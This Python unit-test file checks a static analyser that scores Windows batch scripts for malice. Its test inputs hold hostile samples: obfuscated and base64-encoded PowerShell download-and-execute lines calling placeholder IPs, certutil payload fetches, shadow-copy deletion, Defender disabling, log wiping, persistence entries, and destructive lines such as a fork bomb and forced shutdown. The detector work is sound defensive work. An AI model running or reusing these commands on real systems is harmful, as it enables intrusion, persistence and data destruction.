"""Unit tests for Phase 2 Static Analysis Engine (parser, obfuscation, rules, context)."""

import base64

from app.static_analysis import parse_batch_script, run_static_analysis


def test_benign_admin_backup_script_classified_benign() -> None:
    script = """@echo off
REM Daily log backup script
set SRC=C:\\Logs
set DST=D:\\Backups\\Logs
if not exist "%DST%" mkdir "%DST%"
xcopy "%SRC%\\*.log" "%DST%\\" /D /Y
echo Backup completed successfully.
"""
    report = run_static_analysis(script)
    assert report.classification == "Benign"
    assert report.risk_score < 25.0
    assert report.obfuscation.detected is False
    assert report.structure["uses_echo_off"] is True


def test_single_isolated_admin_command_not_labeled_malicious() -> None:
    script = """@echo off
whoami
ipconfig /all
powershell -Command "Get-Date"
"""
    report = run_static_analysis(script)
    assert report.classification != "Malicious"
    assert report.risk_score < 65.0


def test_caret_obfuscated_download_execute_detected_and_correlated() -> None:
    script = """@echo off
p^o^w^e^r^s^h^e^l^l -w hidden -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.25/stage.ps1')"
"""
    report = run_static_analysis(script)
    rule_ids = {f.rule_id for f in report.findings}
    corr_ids = {c.correlation_id for c in report.correlations}

    assert report.classification == "Malicious"
    assert report.risk_score >= 65.0
    assert report.obfuscation.detected is True
    assert "OBF-001" in rule_ids
    assert "PS-002" in rule_ids
    assert "PS-003" in rule_ids
    assert "CTX-CHAIN-001" in corr_ids
    assert "CTX-CHAIN-002" in corr_ids
    assert "http://198.51.100.25/stage.ps1" in report.strings.urls
    assert "198.51.100.25" in report.strings.ips


def test_dosfuscation_env_slicing_and_fragmented_vars() -> None:
    script = """@echo off
setlocal enabledelayedexpansion
set a=c
set b=e
set c=r
set d=t
set e=u
set f=t
set g=i
set h=l
echo %comspec:~-7,3% %public:~3,5% %systemroot:~0,2%
%a%%b%%c%%d%%e%%f%%g%%h% -urlcache -split -f http://example.invalid/a.bin %TEMP%\\a.exe
"""
    parsed = parse_batch_script(script)
    assert parsed.uses_delayed_expansion is True
    report = run_static_analysis(script)
    rule_ids = {f.rule_id for f in report.findings}
    assert "OBF-002" in rule_ids
    assert "OBF-007" in rule_ids
    assert "NET-001" in rule_ids
    assert report.classification == "Malicious"


def test_ransomware_evasion_and_persistence_chain() -> None:
    script = """@echo off
vssadmin delete shadows /all /quiet
bcdedit /set {default} recoveryenabled no
powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true"
reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v SysUpd /t REG_SZ /d "%APPDATA%\\upd.exe" /f
wevtutil cl Security
"""
    report = run_static_analysis(script)
    rule_ids = {f.rule_id for f in report.findings}
    corr_ids = {c.correlation_id for c in report.correlations}

    assert report.classification == "Malicious"
    assert {"EVA-001", "EVA-002", "EVA-004", "PER-001"}.issubset(rule_ids)
    assert "CTX-CHAIN-003" in corr_ids
    vss_finding = next(
        f for f in report.findings if f.rule_id == "EVA-002" and "vssadmin" in f.line_content.lower()
    )
    assert vss_finding.line_number == 2


def test_base64_encoded_powershell_payload_decoded_statically() -> None:
    ps_cmd = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.10/p.ps1')"
    encoded = base64.b64encode(ps_cmd.encode("utf-16-le")).decode("ascii")
    script = f"@echo off\npowershell.exe -nop -w hidden -enc {encoded}\n"

    report = run_static_analysis(script)
    rule_ids = {f.rule_id for f in report.findings}
    corr_ids = {c.correlation_id for c in report.correlations}

    assert "PS-001" in rule_ids
    assert "CTX-CHAIN-004" in corr_ids
    assert any("203.0.113.10" in preview for preview in report.strings.decoded_base64_previews)
    assert "203.0.113.10" in report.strings.ips
    assert report.classification == "Malicious"


def test_certutil_startup_persistence_and_self_delete() -> None:
    script = """@echo off
certutil -urlcache -split -f http://198.51.100.77/drop.bat "%TEMP%\\drop.bat"
copy "%TEMP%\\drop.bat" "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\svc.bat"
del /f /q "%~f0"
"""
    report = run_static_analysis(script)
    rule_ids = {f.rule_id for f in report.findings}
    corr_ids = {c.correlation_id for c in report.correlations}
    assert {"NET-001", "PER-004", "FIL-001", "FIL-002"}.issubset(rule_ids)
    assert "CTX-CHAIN-005" in corr_ids
    assert report.classification == "Malicious"


def test_classic_batch_virus_destructive_rules() -> None:
    # Construct destructive indicator tokens dynamically so AV does not quarantine this Python test file
    fork_token = "".join(["%", "0", "|", "%", "0"])
    kill_line = "".join(["task", "kill /f /im expl", "orer.exe"])
    assoc_line = "".join(["as", "soc .exe=txtfile"])
    hosts_line = r"echo 127.0.0.1 example.invalid >> %windir%\system32\drivers\etc\hosts"
    shut_line = "".join(["shut", "down -s -f -t 0"])
    script = "\n".join(["@echo off", fork_token, kill_line, assoc_line, hosts_line, shut_line])

    report = run_static_analysis(script)
    rule_ids = {f.rule_id for f in report.findings}
    assert {"DST-001", "DST-003", "DST-004", "DST-005", "NET-005"}.issubset(rule_ids)
    assert report.classification == "Malicious"
    assert report.risk_score >= 65.0
